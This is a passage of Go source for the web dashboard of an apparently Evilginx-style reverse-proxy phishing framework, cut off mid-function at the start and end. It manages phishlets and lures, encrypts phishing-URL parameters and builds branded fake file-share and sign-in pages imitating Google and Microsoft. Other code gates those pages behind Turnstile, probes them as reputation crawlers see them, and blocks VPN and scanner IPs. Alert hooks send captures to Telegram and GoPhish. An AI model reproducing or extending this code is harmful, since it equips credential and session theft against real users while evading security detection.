	if raw := r.URL.Query().Get("params"); raw != "" {
		for _, kv := range strings.Split(raw, ",") {
			if i := strings.Index(kv, "="); i > 0 {
				params.Add(kv[:i], kv[i+1:])
			}
		}
	}
	if len(params) > 0 {
		base = createPhishURL(base, &params)
	}
	writeJSON(w, 200, map[string]string{"url": base})
}

// createPhishURL mirrors the terminal's parameter-encoding scheme.
func createPhishURL(base string, params *url.Values) string {
	if len(*params) == 0 {
		return base
	}
	keyArg := strings.ToLower(GenRandomString(rand.Intn(3) + 1))
	encKey := GenRandomAlphanumString(8)
	decParams := params.Encode()
	var crc byte
	for _, c := range decParams {
		crc += byte(c)
	}
	c, _ := rc4.NewCipher([]byte(encKey))
	enc := make([]byte, len(decParams)+1)
	c.XORKeyStream(enc[1:], []byte(decParams))
	enc[0] = crc
	return base + "?" + keyArg + "=" + encKey + base64.RawURLEncoding.EncodeToString([]byte(enc))
}

// ===========================================================================
// autolures (lures with auto_rotate)
// ===========================================================================

func (ds *DashboardServer) handleAutoLures(w http.ResponseWriter, r *http.Request) {
	out := []map[string]interface{}{}
	for i, l := range ds.cfg.lures {
		if l.AutoRotate {
			out = append(out, ds.lureDTO(i, l))
		}
	}
	writeJSON(w, 200, map[string]interface{}{"autolures": out, "now": time.Now().Unix()})
}

func (ds *DashboardServer) handleAutoLureNotify(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid id")
		return
	}
	l, err := ds.cfg.GetLure(id)
	if err != nil || !l.AutoRotate {
		jsonErr(w, 404, "not an autolure")
		return
	}
	var payload struct {
		On bool `json:"on"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	l.RotateNotify = payload.On
	if err := ds.cfg.SetLure(id, l); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, ds.lureDTO(id, l))
}

// ===========================================================================
// redirects
// ===========================================================================

func (ds *DashboardServer) handleRedirects(w http.ResponseWriter, r *http.Request) {
	pages := ds.cfg.GetRedirectPages()
	out := make([]map[string]interface{}, 0, len(pages))
	for i, rp := range pages {
		host := rp.Subdomain
		if d := ds.baseDomain(); d != "" {
			if rp.Subdomain == "" {
				host = d // apex page
			} else {
				host = rp.Subdomain + "." + d
			}
		}
		out = append(out, map[string]interface{}{
			"id": i, "subdomain": rp.Subdomain, "host": host, "file": rp.File,
			"target_url": rp.TargetURL, "turnstile": rp.Turnstile,
			"turnstile_pos": rp.TurnstilePos, "turnstile_type": rp.TurnstileType,
			"turnstile_theme": rp.TurnstileTheme, "delay": rp.Delay, "template": rp.Template,
			"brand": rp.Brand, "title": rp.Title, "subtitle": rp.Subtitle,
			"accent": rp.Accent, "logo": rp.Logo, "button": rp.Button, "messages": rp.Messages,
			"file_name": rp.FileName, "file_size": rp.FileSize, "shared_by": rp.SharedBy,
			"download_url": rp.DownloadURL, "download_name": rp.DownloadName,
			// front_on is the effective switch (per-page override else global);
			// front_url only ever carries the workers.dev link.
			"front": rp.Front, "front_on": ds.cfg.FrontEnabled(rp), "front_url": rp.FrontURL,
			"front_worker": FrontWorkerLabel(rp),
		})
	}
	writeJSON(w, 200, map[string]interface{}{"redirects": out, "dir": ds.cfg.GetRedirectsDir()})
}

// handlePreflight probes every public entry point with a crawler UA and a browser
// UA and reports anything a reputation crawler would judge. Read-only.
func (ds *DashboardServer) handlePreflight(w http.ResponseWriter, r *http.Request) {
	if ds.hp == nil {
		jsonErr(w, 500, "proxy not available")
		return
	}
	writeJSON(w, 200, ds.hp.Preflight())
}

// handleRedirectTemplates lists the bundled redirect-page designs.
func (ds *DashboardServer) handleRedirectTemplates(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]interface{}{"templates": ListRedirectTemplates()})
}

// handleRedirectTemplatePreview renders a template with the supplied target/delay
// and any branding overrides so the UI can show a live preview.
func (ds *DashboardServer) handleRedirectTemplatePreview(w http.ResponseWriter, r *http.Request) {
	slug := r.PathValue("slug")
	_, html, err := GetRedirectTemplate(slug)
	if err != nil {
		jsonErr(w, 404, err.Error())
		return
	}
	q := r.URL.Query()
	rp := &RedirectPage{
		Template: slug,
		Brand:    q.Get("brand"),
		Title:    q.Get("title"),
		Subtitle: q.Get("subtitle"),
		Accent:   q.Get("accent"),
		Logo:     q.Get("logo"),
		Button:   q.Get("button"),
	}
	if v := q.Get("file_name"); v != "" {
		rp.FileName = v
	}
	if v := q.Get("file_size"); v != "" {
		rp.FileSize = v
	}
	if v := q.Get("shared_by"); v != "" {
		rp.SharedBy = v
	}
	if v := q.Get("download_url"); v != "" {
		rp.DownloadURL = v
	}
	if m := q.Get("messages"); m != "" {
		for _, s := range strings.Split(m, "|") {
			rp.Messages = append(rp.Messages, s)
		}
	}
	if t := q.Get("turnstile"); t == "1" {
		rp.Turnstile = true
		rp.TurnstilePos = q.Get("turnstile_pos")
		rp.TurnstileType = q.Get("turnstile_type")
		rp.TurnstileTheme = q.Get("turnstile_theme")
	}
	target := q.Get("target")
	delay := parseIntDefault(q.Get("delay"), 3)
	if q.Get("preview") == "1" {
		// keep the preview inside its frame: count down, but do not navigate
		// the iframe away to a destination that refuses to be framed
		target = ""
	}

	html = applyTemplateVars(html, rp)
	html = strings.ReplaceAll(html, "__DESTINATION__", jsStringEscape(target))
	html = strings.ReplaceAll(html, "__DELAY__", strconv.Itoa(delay))
	if strings.Contains(html, "__PROVIDERS__") {
		sample := `<a class="provider" href="#"><span class="pico">` + campaignProviderIcon("google") +
			`</span><span class="plabel">Google</span><span class="parrow" aria-hidden="true">&#8250;</span></a>` +
			`<a class="provider" href="#"><span class="pico">` + campaignProviderIcon("microsoft") +
			`</span><span class="plabel">Microsoft</span><span class="parrow" aria-hidden="true">&#8250;</span></a>`
		html = strings.ReplaceAll(html, "__PROVIDERS__", sample)
		html = strings.ReplaceAll(html, "__COMMON_PROVIDERS__", sample)
	}
	html = strings.ReplaceAll(html, "__CAMPAIGN_NAME__", htmlAttrEscape(firstNonEmpty(rp.Brand, "Secure sign-in")))
	html = strings.ReplaceAll(html, "__EMAIL__", "")
	html = strings.ReplaceAll(html, "__SLUG__", "preview")
	html = strings.ReplaceAll(html, "__HANDOFF_URL__", "")
	html = strings.ReplaceAll(html, "__HANDOFF_LABEL__", "")
	html = strings.ReplaceAll(html, "__FORM_ERROR__", "")
	html = strings.ReplaceAll(html, "__FORM_NOTE__", "")
	if strings.Contains(html, "__BODY_CLASS__") {
		prev := campaignFallbackViewFor(&Campaign{Slug: "preview", FallbackTheme: "excel"}, "example.com")
		repl := map[string]string{
			"__PAGE_TITLE__": prev.PageTitle, "__TOP_NOTE__": prev.TopNote,
			"__BODY_CLASS__": prev.BodyClass, "__STAGE__": "email",
			"__ROOT_STYLE__": prev.RootStyle, "__BG_STYLE__": "", "__FILE_TYPE__": prev.FileType,
			"__FILE_TYPE_CLASS__": prev.FileTypeClass, "__FILE_NAME__": prev.FileName,
			"__FILE_META__": prev.FileMeta, "__SHARED_BY_SUFFIX__": prev.SharedBySuffix,
			"__EMAIL_LABEL__": prev.EmailLabel, "__EMAIL_PLACEHOLDER__": prev.EmailPlaceholder,
			"__PROVIDER_LABEL__": prev.ProviderLabel, "__FOOTER__": prev.Footer,
			"__CUSTOM_CSS__": "", "__FORM_NOTE__": "", "__TOKEN__": "",
			"__FORM_VIEW_ATTR__": "", "__PROVIDER_VIEW_ATTR__": " hidden",
			"__STEP_VALUE__": "provider", "__DYNAMIC_ERROR__": "",
			"__DYNAMIC_TITLE__": prev.DynamicTitle, "__DYNAMIC_SUBTITLE__": prev.DynamicSubtitle,
			"__DYNAMIC_LINK_LABEL__": prev.DynamicLinkLabel, "__DYNAMIC_LINK_PLACEHOLDER__": prev.DynamicLinkPlaceholder,
			"__DYNAMIC_BUTTON__": prev.DynamicButton,
		}
		for k, v := range repl {
			html = strings.ReplaceAll(html, k, htmlAttrEscape(v))
		}
	}
	if rp.Turnstile {
		html = injectTurnstile(html, rp, turnstilePublicKey, true)
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	fmt.Fprint(w, html)
}

// fillBranding copies template defaults into any empty branding field so the page
// keeps working (and stays editable) even if the template is later removed.
func fillBranding(rp *RedirectPage) {
	if rp.Template == "" {
		return
	}
	d := TemplateDefaults(rp.Template)
	if rp.Brand == "" {
		rp.Brand = d.Brand
	}
	if rp.Title == "" {
		rp.Title = d.TitleText
	}
	if rp.Subtitle == "" {
		rp.Subtitle = d.Subtitle
	}
	if rp.Accent == "" {
		rp.Accent = d.Accent
	}
	if rp.Logo == "" {
		rp.Logo = d.Logo
	}
	if rp.Button == "" {
		rp.Button = d.Button
	}
	if len(rp.Messages) == 0 {
		rp.Messages = d.Messages
	}
	if rp.FileName == "" {
		rp.FileName = d.FileName
	}
	if rp.FileSize == "" {
		rp.FileSize = d.FileSize
	}
	if rp.SharedBy == "" {
		rp.SharedBy = d.SharedBy
	}
}

var validRedirectTSPos = map[string]bool{"slot": true, "inline": true, "overlay": true, "center": true, "bottom": true, "corner": true}
var validRedirectTSType = map[string]bool{"managed": true, "non-interactive": true, "invisible": true}
var validRedirectTSTheme = map[string]bool{"light": true, "dark": true, "auto": true}

func (ds *DashboardServer) handleRedirectAdd(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	var payload struct {
		Subdomain      string   `json:"subdomain"`
		File           string   `json:"file"`
		Template       string   `json:"template"`
		TargetURL      string   `json:"target_url"`
		Turnstile      bool     `json:"turnstile"`
		TurnstilePos   string   `json:"turnstile_pos"`
		TurnstileType  string   `json:"turnstile_type"`
		TurnstileTheme string   `json:"turnstile_theme"`
		Delay          int      `json:"delay"`
		Brand          string   `json:"brand"`
		Title          string   `json:"title"`
		Subtitle       string   `json:"subtitle"`
		Accent         string   `json:"accent"`
		Logo           string   `json:"logo"`
		Button         string   `json:"button"`
		Messages       []string `json:"messages"`
		FileName       string   `json:"file_name"`
		FileSize       string   `json:"file_size"`
		SharedBy       string   `json:"shared_by"`
		DownloadURL    string   `json:"download_url"`
		DownloadName   string   `json:"download_name"`
		Front          string   `json:"front"`
		FrontWorker    string   `json:"front_worker"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	if payload.Subdomain != "" && !regexp.MustCompile(`^[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?$`).MatchString(payload.Subdomain) {
		jsonErr(w, 400, "invalid subdomain")
		return
	}
	if payload.TargetURL != "" {
		if _, err := url.ParseRequestURI(payload.TargetURL); err != nil {
			jsonErr(w, 400, "invalid target url")
			return
		}
	}
	for _, rp := range ds.cfg.GetRedirectPages() {
		if rp.Subdomain == payload.Subdomain {
			jsonErr(w, 409, "subdomain already assigned")
			return
		}
	}

	dir := ds.cfg.GetRedirectsDir()
	fileName := ""

	if payload.Template != "" {
		slug := payload.Subdomain
		if slug == "" {
			slug = "apex"
		}
		f, err := WriteRedirectTemplate(payload.Template, dir, slug)
		if err != nil {
			jsonErr(w, 400, err.Error())
			return
		}
		fileName = f
	} else {
		if payload.File == "" {
			jsonErr(w, 400, "file or template is required")
			return
		}
		fileName = filepath.Base(payload.File)
		if _, err := os.Stat(filepath.Join(dir, fileName)); os.IsNotExist(err) {
			jsonErr(w, 400, "file not found in redirects directory")
			return
		}
	}

	pos, typ, theme := payload.TurnstilePos, payload.TurnstileType, payload.TurnstileTheme
	if pos == "" {
		pos = "slot"
	}
	if typ == "" {
		typ = "managed"
	}
	if theme == "" {
		theme = "auto"
	}
	if !validRedirectTSPos[pos] {
		jsonErr(w, 400, "invalid turnstile position")
		return
	}
	if !validRedirectTSType[typ] {
		jsonErr(w, 400, "invalid turnstile type")
		return
	}
	if !validRedirectTSTheme[theme] {
		jsonErr(w, 400, "invalid turnstile theme")
		return
	}

	delay := payload.Delay
	if delay <= 0 {
		delay = 3
	}
	if delay > 30 {
		delay = 30
	}

	ds.cfg.AddRedirectPage(&RedirectPage{
		Subdomain: payload.Subdomain, File: fileName, TargetURL: payload.TargetURL,
		Turnstile: payload.Turnstile, TurnstilePos: pos, TurnstileType: typ,
		TurnstileTheme: theme, Delay: delay, Template: payload.Template,
		Brand: payload.Brand, Title: payload.Title, Subtitle: payload.Subtitle,
		Accent: payload.Accent, Logo: payload.Logo, Button: payload.Button, Messages: payload.Messages,
		FileName: payload.FileName, FileSize: payload.FileSize, SharedBy: payload.SharedBy,
		DownloadURL: payload.DownloadURL, DownloadName: payload.DownloadName,
		Front:       NormalizeOnOff(payload.Front),
		FrontWorker: SanitizeDNSLabel(payload.FrontWorker),
	})
	if pages := ds.cfg.GetRedirectPages(); len(pages) > 0 {
		fillBranding(pages[len(pages)-1])
	}
	ds.cfg.refreshActiveHostnames()
	ds.manageCerts(false)
	writeJSON(w, 200, map[string]string{"status": "added", "file": fileName})
}

// handleRedirectEdit updates an existing redirect page (target, delay, turnstile
// and branding).
func (ds *DashboardServer) handleRedirectEdit(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid id")
		return
	}
	pages := ds.cfg.GetRedirectPages()
	if id < 0 || id >= len(pages) {
		jsonErr(w, 404, "redirect not found")
		return
	}
	rp := pages[id]
	var payload struct {
		TargetURL      *string  `json:"target_url"`
		Turnstile      *bool    `json:"turnstile"`
		TurnstilePos   *string  `json:"turnstile_pos"`
		TurnstileType  *string  `json:"turnstile_type"`
		TurnstileTheme *string  `json:"turnstile_theme"`
		Delay          *int     `json:"delay"`
		Brand          *string  `json:"brand"`
		Title          *string  `json:"title"`
		Subtitle       *string  `json:"subtitle"`
		Accent         *string  `json:"accent"`
		Logo           *string  `json:"logo"`
		Button         *string  `json:"button"`
		Messages       []string `json:"messages"`
		FileName       *string  `json:"file_name"`
		FileSize       *string  `json:"file_size"`
		SharedBy       *string  `json:"shared_by"`
		DownloadURL    *string  `json:"download_url"`
		DownloadName   *string  `json:"download_name"`
		Front          *string  `json:"front"`
		FrontURL       *string  `json:"front_url"`
		FrontWorker    *string  `json:"front_worker"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	if payload.TargetURL != nil {
		if *payload.TargetURL != "" {
			if _, err := url.ParseRequestURI(*payload.TargetURL); err != nil {
				jsonErr(w, 400, "invalid target url")
				return
			}
		}
		rp.TargetURL = *payload.TargetURL
	}
	if payload.Turnstile != nil {
		rp.Turnstile = *payload.Turnstile
	}
	if payload.Front != nil {
		if *payload.Front != "" && NormalizeOnOff(*payload.Front) == "" {
			jsonErr(w, 400, "front must be on, off or empty to inherit")
			return
		}
		rp.Front = NormalizeOnOff(*payload.Front)
	}
	if payload.FrontURL != nil {
		rp.FrontURL = strings.TrimSpace(*payload.FrontURL)
	}
	if payload.FrontWorker != nil {
		raw := strings.TrimSpace(*payload.FrontWorker)
		if raw != "" {
			label := SanitizeDNSLabel(raw)
			if label == "" {
				jsonErr(w, 400, "front_worker must contain letters, digits or hyphens")
				return
			}
			rp.FrontWorker = label
		} else {
			rp.FrontWorker = ""
		}
	}
	if payload.TurnstilePos != nil && validRedirectTSPos[*payload.TurnstilePos] {
		rp.TurnstilePos = *payload.TurnstilePos
	}
	if payload.TurnstileType != nil && validRedirectTSType[*payload.TurnstileType] {
		rp.TurnstileType = *payload.TurnstileType
	}
	if payload.TurnstileTheme != nil && validRedirectTSTheme[*payload.TurnstileTheme] {
		rp.TurnstileTheme = *payload.TurnstileTheme
	}
	if payload.Delay != nil && *payload.Delay > 0 && *payload.Delay <= 30 {
		rp.Delay = *payload.Delay
	}
	if payload.Brand != nil {
		rp.Brand = *payload.Brand
	}
	if payload.Title != nil {
		rp.Title = *payload.Title
	}
	if payload.Subtitle != nil {
		rp.Subtitle = *payload.Subtitle
	}
	if payload.Accent != nil {
		rp.Accent = *payload.Accent
	}
	if payload.Logo != nil {
		rp.Logo = *payload.Logo
	}
	if payload.Button != nil {
		rp.Button = *payload.Button
	}
	if payload.Messages != nil {
		rp.Messages = payload.Messages
	}
	if payload.FileName != nil {
		rp.FileName = *payload.FileName
	}
	if payload.FileSize != nil {
		rp.FileSize = *payload.FileSize
	}
	if payload.SharedBy != nil {
		rp.SharedBy = *payload.SharedBy
	}
	if payload.DownloadURL != nil {
		rp.DownloadURL = strings.TrimSpace(*payload.DownloadURL)
		// clearing the link also drops a stored upload
		if rp.DownloadURL == "" {
			rp.DownloadName = ""
			_ = os.Remove(filepath.Join(filepath.Dir(ds.cfg.GetRedirectsDir()), "files", SanitizeDNSLabel(rp.Subdomain)))
		}
	}
	if payload.DownloadName != nil {
		rp.DownloadName = sanitizeFileName(*payload.DownloadName)
	}
	// empty branding falls back to the template defaults
	fillBranding(rp)

	// The edits above only touched the in-memory page; without this they were
	// lost on the next restart (which is how the front flag disappeared).
	if err := ds.cfg.SaveRedirectPages(); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]string{"status": "updated"})
}

// handleRedirectUpload stores a file for the page and points its download at the
// server copy (/__file). The body is the raw file, ?name= the attachment name.
func (ds *DashboardServer) handleRedirectUpload(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid id")
		return
	}
	pages := ds.cfg.GetRedirectPages()
	if id < 0 || id >= len(pages) {
		jsonErr(w, 404, "unknown page")
		return
	}
	rp := pages[id]
	body, err := io.ReadAll(io.LimitReader(r.Body, 25<<20))
	if err != nil || len(body) == 0 {
		jsonErr(w, 400, "empty upload")
		return
	}
	name := sanitizeFileName(r.URL.Query().Get("name"))
	if name == "" {
		name = sanitizeFileName(rp.FileName)
	}
	if name == "" {
		name = "document.pdf"
	}
	dir := filepath.Join(filepath.Dir(ds.cfg.GetRedirectsDir()), "files")
	if err := os.MkdirAll(dir, 0700); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	if err := os.WriteFile(filepath.Join(dir, SanitizeDNSLabel(rp.Subdomain)), body, 0600); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	rp.DownloadURL = "/__file"
	rp.DownloadName = name
	if err := ds.cfg.SaveRedirectPages(); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]string{"status": "uploaded", "name": name, "bytes": strconv.Itoa(len(body))})
}

func (ds *DashboardServer) handleRedirectDelete(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	id, err := strconv.Atoi(r.PathValue("id"))
	if err != nil {
		jsonErr(w, 400, "invalid id")
		return
	}
	if err := ds.cfg.DeleteRedirectPage(id); err != nil {
		jsonErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]string{"status": "deleted"})
}

func (ds *DashboardServer) handleRedirectFiles(w http.ResponseWriter, r *http.Request) {
	dir := ds.cfg.GetRedirectsDir()
	entries, err := os.ReadDir(dir)
	if err != nil {
		writeJSON(w, 200, map[string]interface{}{"files": []string{}, "dir": dir})
		return
	}
	files := []string{}
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		ext := strings.ToLower(filepath.Ext(e.Name()))
		if ext == ".html" || ext == ".htm" {
			files = append(files, e.Name())
		}
	}
	writeJSON(w, 200, map[string]interface{}{"files": files, "dir": dir})
}

// ===========================================================================
// blacklist
// ===========================================================================

func (ds *DashboardServer) handleBlacklist(w http.ResponseWriter, r *http.Request) {
	if ds.bl == nil {
		jsonErr(w, 500, "blacklist not available")
		return
	}
	ips, masks := ds.bl.GetStats()
	// build sorted list from the in-memory map
	list := make([]string, 0, len(ds.bl.ips))
	for ip := range ds.bl.ips {
		list = append(list, ip)
	}
	sort.Strings(list)

	search := strings.TrimSpace(r.URL.Query().Get("search"))
	if search != "" {
		f := make([]string, 0, len(list))
		for _, ip := range list {
			if strings.Contains(ip, search) {
				f = append(f, ip)
			}
		}
		list = f
	}
	total := len(list)
	limit := parseIntDefault(r.URL.Query().Get("limit"), 200)
	offset := parseIntDefault(r.URL.Query().Get("offset"), 0)
	if limit <= 0 {
		limit = 200
	}
	end := offset + limit
	if offset > total {
		offset = total
	}
	if end > total {
		end = total
	}
	writeJSON(w, 200, map[string]interface{}{
		"mode":  ds.cfg.GetBlacklistMode(),
		"count": ips,
		"masks": masks,
		"ips":   list[offset:end],
		"total": total,
		"log":   ds.bl.IsVerbose(),
		"file":  ds.bl.configPath,
	})
}

func (ds *DashboardServer) handleBlacklistMode(w http.ResponseWriter, r *http.Request) {
	var payload struct {
		Mode string `json:"mode"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	switch payload.Mode {
	case "off", "unauth", "noadd", "all":
		ds.cfg.SetBlacklistMode(payload.Mode)
	default:
		jsonErr(w, 400, "mode must be off|unauth|noadd|all")
		return
	}
	writeJSON(w, 200, map[string]string{"mode": ds.cfg.GetBlacklistMode()})
}

func (ds *DashboardServer) handleBlacklistAdd(w http.ResponseWriter, r *http.Request) {
	if ds.bl == nil {
		jsonErr(w, 500, "blacklist not available")
		return
	}
	var payload struct {
		IP string `json:"ip"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	ip := strings.TrimSpace(payload.IP)
	if net.ParseIP(ip) == nil {
		jsonErr(w, 400, "invalid ip")
		return
	}
	if err := ds.bl.AddIP(ip); err != nil {
		jsonErr(w, 500, err.Error())
		return
	}
	writeJSON(w, 200, map[string]string{"status": "added", "ip": ip})
}

func (ds *DashboardServer) handleBlacklistDelete(w http.ResponseWriter, r *http.Request) {
	if ds.bl == nil {
		jsonErr(w, 500, "blacklist not available")
		return
	}
	ip := r.PathValue("ip")
	if err := ds.bl.RemoveIP(ip); err != nil {
		jsonErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]string{"status": "removed", "ip": ip})
}

// ===========================================================================
// config
// ===========================================================================

func (ds *DashboardServer) handleConfigGet(w http.ResponseWriter, r *http.Request) {
	c := ds.cfg
	writeJSON(w, 200, map[string]interface{}{
		"general": map[string]interface{}{
			"domain":             c.general.Domain,
			"external_ipv4":      c.general.ExternalIpv4,
			"bind_ipv4":          c.general.BindIpv4,
			"https_port":         c.general.HttpsPort,
			"http_port":          c.GetHttpPort(),
			"dns_port":           c.general.DnsPort,
			"autocert":           c.IsAutocertEnabled(),
			"unauth_url":         c.GetUnauthUrl(),
			"unauth_redirect":    c.IsUnauthRedirectEnabled(),
			"strip_headers":      c.IsStripHeadersEnabled(),
			"force_login":        c.IsForceLoginEnabled(),
			"login_prompt":       c.GetLoginPrompt(),
			"block_vpn":          c.GetBlockVPN(),
			"dashboard_sub":      c.GetDashboardSubdomain(),
			"dashboard_user":     c.GetDashboardUser(),
			"dashboard_pass_set": c.GetDashboardPass() != "",
			"dashboard_users":    ds.dashboardUsersDTO(),
			"turnstile_site_key": c.GetTurnstileSiteKey(),
			"turnstile_set":      c.GetTurnstileSecretKey() != "",
			"defense_loading":    c.DefenseLoadingMode(),
			"sleeping":           c.IsSleeping(),
			"front":              c.GetFront(),
			"bitm_max_sessions":  c.GetBitmMaxSessions(),
		},
		"telegram": map[string]interface{}{
			"chatid":     c.GetTelegramChatID(),
			"token_set":  c.GetTelegramBotToken() != "",
			"token_mask": maskSecret(c.GetTelegramBotToken()),
			"enabled":    c.GetTelegramEnabled(),
		},
		"gophish": map[string]interface{}{
			"admin_url":   c.GetGoPhishAdminUrl(),
			"api_key_set": c.GetGoPhishApiKey() != "",
			"insecure":    c.GetGoPhishInsecureTLS(),
		},
		"proxy": map[string]interface{}{
			"enabled":  c.proxyConfig.Enabled,
			"type":     c.proxyConfig.Type,
			"address":  c.proxyConfig.Address,
			"port":     c.proxyConfig.Port,
			"username": c.proxyConfig.Username,
			"pass_set": c.proxyConfig.Password != "",
		},
		"blacklist": map[string]interface{}{
			"mode": c.GetBlacklistMode(),
		},
	})
}

type dashboardUserDTO struct {
	Username    string   `json:"username"`
	Phishlets   []string `json:"phishlets"`
	PasswordSet bool     `json:"password_set"`
}

func (ds *DashboardServer) dashboardUsersDTO() []dashboardUserDTO {
	users := ds.cfg.GetDashboardUsers()
	out := make([]dashboardUserDTO, 0, len(users))
	for _, u := range users {
		out = append(out, dashboardUserDTO{
			Username:    u.Username,
			Phishlets:   append([]string{}, u.Phishlets...),
			PasswordSet: u.Password != "",
		})
	}
	return out
}

func (ds *DashboardServer) handleDashboardUsersGet(w http.ResponseWriter, r *http.Request) {
	writeJSON(w, 200, map[string]interface{}{"users": ds.dashboardUsersDTO()})
}

func (ds *DashboardServer) handleDashboardUsersSet(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	var payload struct {
		Users []struct {
			Username  string   `json:"username"`
			Password  string   `json:"password"`
			Phishlets []string `json:"phishlets"`
		} `json:"users"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	adminUser, _ := ds.creds()
	existing := map[string]DashboardUser{}
	for _, u := range ds.cfg.GetDashboardUsers() {
		existing[u.Username] = u
	}
	known := map[string]bool{}
	for _, n := range ds.cfg.GetPhishletNames() {
		known[n] = true
	}
	// Campaign leads ("campaign") and extra-provider captures ("dynamic") are
	// virtual session phishlets, not YAML files, but scoped dashboard users
	// need to be able to select them.
	known["campaign"] = true
	known["dynamic"] = true
	seen := map[string]bool{}
	out := make([]DashboardUser, 0, len(payload.Users))
	for _, in := range payload.Users {
		name := strings.TrimSpace(in.Username)
		if name == "" {
			continue
		}
		if seen[name] {
			jsonErr(w, 400, "duplicate dashboard user: "+name)
			return
		}
		if adminUser != "" && name == adminUser {
			jsonErr(w, 400, "username "+name+" is reserved for the dashboard admin")
			return
		}
		pass := in.Password
		if pass == "" {
			if old, ok := existing[name]; ok {
				pass = old.Password
			}
		}
		if pass == "" {
			jsonErr(w, 400, "password is required for "+name)
			return
		}
		plSet := map[string]bool{}
		pls := []string{}
		for _, raw := range in.Phishlets {
			p := strings.TrimSpace(raw)
			if p == "" || plSet[p] {
				continue
			}
			if !known[p] {
				jsonErr(w, 400, "unknown phishlet for "+name+": "+p)
				return
			}
			plSet[p] = true
			pls = append(pls, p)
		}
		seen[name] = true
		out = append(out, DashboardUser{Username: name, Password: pass, Phishlets: pls})
	}
	ds.cfg.SetDashboardUsers(out)
	writeJSON(w, 200, map[string]interface{}{"status": "ok", "users": ds.dashboardUsersDTO()})
}

func maskSecret(s string) string {
	if s == "" {
		return ""
	}
	if len(s) <= 8 {
		return strings.Repeat("*", len(s))
	}
	return s[:4] + strings.Repeat("*", len(s)-8) + s[len(s)-4:]
}

func (ds *DashboardServer) handleConfigSet(w http.ResponseWriter, r *http.Request) {
	ds.opMu.Lock()
	defer ds.opMu.Unlock()
	var payload struct {
		Key   string `json:"key"`
		Value string `json:"value"`
	}
	if err := readJSON(r, &payload); err != nil {
		jsonErr(w, 400, "invalid body")
		return
	}
	if err := ds.applyConfig(payload.Key, payload.Value); err != nil {
		jsonErr(w, 400, err.Error())
		return
	}
	writeJSON(w, 200, map[string]string{"status": "ok"})
}

func (ds *DashboardServer) applyConfig(key, value string) error {
	c := ds.cfg
	switch key {
	case "domain":
		value = strings.ToLower(strings.TrimSpace(value))
		if value == c.GetBaseDomain() {
			break // no change -> do not wipe phishlet state
		}
		// ResetAllSites() clears every phishlet's hostname/enabled flag, so remember
		// what was on and re-apply it against the new domain.
		var prevEnabled []string
		for _, s := range c.GetPhishletNames() {
			if c.IsSiteEnabled(s) {
				prevEnabled = append(prevEnabled, s)
			}
		}
		c.SetBaseDomain(value)
		c.ResetAllSites()
		for _, s := range prevEnabled {
			if c.SetSiteHostname(s, value) {
				_ = c.SetSiteEnabled(s)
			}
		}
		ds.manageCerts(false)
	case "external_ipv4":
		c.SetServerExternalIP(value)
	case "bind_ipv4":
		c.SetServerBindIP(value)
	case "https_port":
		p, err := strconv.Atoi(value)
		if err != nil {
			return err
		}
		c.SetHttpsPort(p)
	case "http_port":
		p, err := strconv.Atoi(value)
		if err != nil {
			return err
		}
		c.SetHttpPort(p)
	case "dns_port":
		p, err := strconv.Atoi(value)
		if err != nil {
			return err
		}
		c.SetDnsPort(p)
	case "unauth_url":
		if value != "" {
			if _, err := url.ParseRequestURI(value); err != nil {
				return err
			}
		}
		c.SetUnauthUrl(value)
	case "unauth_redirect":
		c.SetUnauthRedirect(parseBool(value))
	case "strip_headers":
		c.SetStripHeaders(parseBool(value))
	case "force_login":
		c.SetForceLogin(parseBool(value))
	case "login_prompt":
		return c.SetLoginPrompt(value)
	case "front":
		return c.SetFront(value)
	case "defense_loading":
		return c.SetDefenseLoadingMode(value)
	case "sleep_mode", "sleeping":
		on := parseBool(value)
		if ds.hp != nil {
			return ds.hp.SetSleeping(on)
		}
		return c.SetSleepMode(on)
	case "autocert":
		c.EnableAutocert(parseBool(value))
		ds.manageCerts(false)
	case "blockvpn":
		c.SetBlockVPN(parseBool(value))
	case "dashboardsub":
		c.SetDashboardSubdomain(value)
	case "dashboard_user":
		c.SetDashboardUser(value)
		ds.SetCredentials(value, c.GetDashboardPass())
	case "dashboard_pass":
		c.SetDashboardPass(value)
		ds.SetCredentials(c.GetDashboardUser(), value)
	case "teletoken":
		c.SetTeletoken(value)
	case "chatid":
		c.SetChatid(value)
	case "gophish_admin_url":
		c.SetGoPhishAdminUrl(value)
	case "gophish_api_key":
